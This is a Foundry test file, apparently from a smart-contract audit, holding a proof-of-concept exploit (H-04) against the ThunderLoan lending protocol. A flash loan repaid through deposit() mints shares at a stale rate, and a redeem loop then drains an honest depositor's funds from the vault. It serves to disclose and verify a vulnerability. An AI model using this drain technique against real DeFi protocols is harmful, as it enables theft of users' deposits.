// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import { Test } from "forge-std/Test.sol";
import { ThunderLoan } from "../../src/protocol/ThunderLoan.sol";
import { ThunderLoanUpgraded } from "../../src/upgradedProtocol/ThunderLoanUpgraded.sol";
import { AssetToken } from "../../src/protocol/AssetToken.sol";
import { ERC20Mock } from "@openzeppelin/contracts/mocks/ERC20Mock.sol";
import { MockConstantProductPool } from "../mocks/MockConstantProductPool.sol";
import { MockPoolFactoryReal } from "../mocks/MockPoolFactoryReal.sol";
import { ERC1967Proxy } from "@openzeppelin/contracts/proxy/ERC1967/ERC1967Proxy.sol";
import { IERC20 } from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

/// @notice Flash-loan receiver that repays by calling deposit() instead of repay().
contract DepositRepayer {
    ThunderLoan public immutable s_loan;

    constructor(ThunderLoan loan) {
        s_loan = loan;
    }

    function executeOperation(
        address token,
        uint256 amount,
        uint256 fee,
        address,
        bytes calldata
    )
        external
        returns (bool)
    {
        // @> repay via deposit: mints shares at the CURRENT rate, then deposit() itself
        //    inflates the rate on an UNCOLLECTED oracle fee before transferring principal.
        IERC20(token).approve(address(s_loan), amount + fee);
        s_loan.deposit(IERC20(token), amount + fee);
        return true;
    }
}

/// @title PoC (H-04): flash loan repaid via deposit() drains the entire vault (v1)
/// @notice v1 deposit() mints shares, then calls updateExchangeRate(getCalculatedFee(amount))
///         WITHOUT collecting that fee. Repaying a flash loan through deposit() therefore
///         mints shares at the pre-fee rate and re-inflates the rate -> redeeming the shares
///         pays back more than was deposited -> full vault drain, no oracle game needed.
contract PocFlashLoanRepayViaDeposit is Test {
    ThunderLoan public tl;
    AssetToken public asset;
    ERC20Mock public weth;
    ERC20Mock public tokenA;
    MockConstantProductPool public pool;
    MockPoolFactoryReal public factory;

    address lp = makeAddr("lp");
    address attacker = makeAddr("attacker");

    function setUp() public {
        ThunderLoan tlImpl = new ThunderLoan();
        weth = new ERC20Mock();
        tokenA = new ERC20Mock();
        pool = new MockConstantProductPool(tokenA, weth, 200_000e18, 200_000_000e18); // 1 tokenA = 1000 weth
        tokenA.mint(address(pool), 200_000e18);
        weth.mint(address(pool), 200_000_000e18);
        factory = new MockPoolFactoryReal();
        factory.createPoolFor(address(tokenA), pool);
        ERC1967Proxy proxy = new ERC1967Proxy(address(tlImpl), "");
        tl = ThunderLoan(address(proxy));
        tl.initialize(address(factory));
        vm.prank(address(this));
        asset = tl.setAllowedToken(tokenA, true);
    }

    function test_PoC_DepositRepay_DrainsVault() public {
        // Honest LP supplies 100k tokenA
        tokenA.mint(lp, 100_000e18);
        vm.startPrank(lp);
        tokenA.approve(address(tl), type(uint256).max);
        tl.deposit(tokenA, 100_000e18);
        vm.stopPrank();
        uint256 lpShares = asset.balanceOf(lp);

        // Attacker funds the DepositRepayer with everything EXCEPT the borrowed amount
        DepositRepayer repayer = new DepositRepayer(tl);
        // borrow 50k; fee_loan = 0.3% of (50k * 1000 weth) in token units = 150k
        // repayment = amount + fee = 200k == pre-funded 150k + borrowed 50k
        tokenA.mint(address(repayer), 150_000e18);
        vm.prank(attacker);
        tl.flashloan(address(repayer), tokenA, 50_000e18, "");

        // Attack contract now holds freshly-minted (and freshly re-inflated) shares
        uint256 shares = asset.balanceOf(address(repayer));
        // hand them to the attacker
        vm.prank(address(repayer));
        asset.transfer(attacker, shares);

        // Attacker redeems iteratively, draining the vault to dust
        vm.startPrank(attacker);
        for (uint256 i = 0; i < 1000; i++) {
            uint256 backing = tokenA.balanceOf(address(asset));
            uint256 myShares = asset.balanceOf(attacker);
            if (backing == 0 || myShares == 0) break;
            uint256 rate = asset.getExchangeRate();
            uint256 toRedeem = (backing * 1e18) / rate;
            if (toRedeem == 0) break;
            if (toRedeem > myShares) toRedeem = myShares;
            tl.redeem(tokenA, toRedeem);
        }
        vm.stopPrank();

        // Vault drained to dust; attacker net profit ~= LP's full 100k deposit
        emit log_named_uint("vault backing after", tokenA.balanceOf(address(asset)));
        emit log_named_uint("attacker net profit", tokenA.balanceOf(attacker) - 150_000e18);
        assertLt(tokenA.balanceOf(address(asset)), 1e6, "vault drained to zero");
        assertGt(tokenA.balanceOf(attacker), 150_000e18, "attacker extracted more than he funded");
        assertGt(tokenA.balanceOf(attacker) - 150_000e18, 99_000e18, "stole ~the full LP deposit");

        // LP can no longer withdraw: backing is gone
        vm.startPrank(lp);
        vm.expectRevert();
        tl.redeem(tokenA, lpShares);
        vm.stopPrank();
    }
}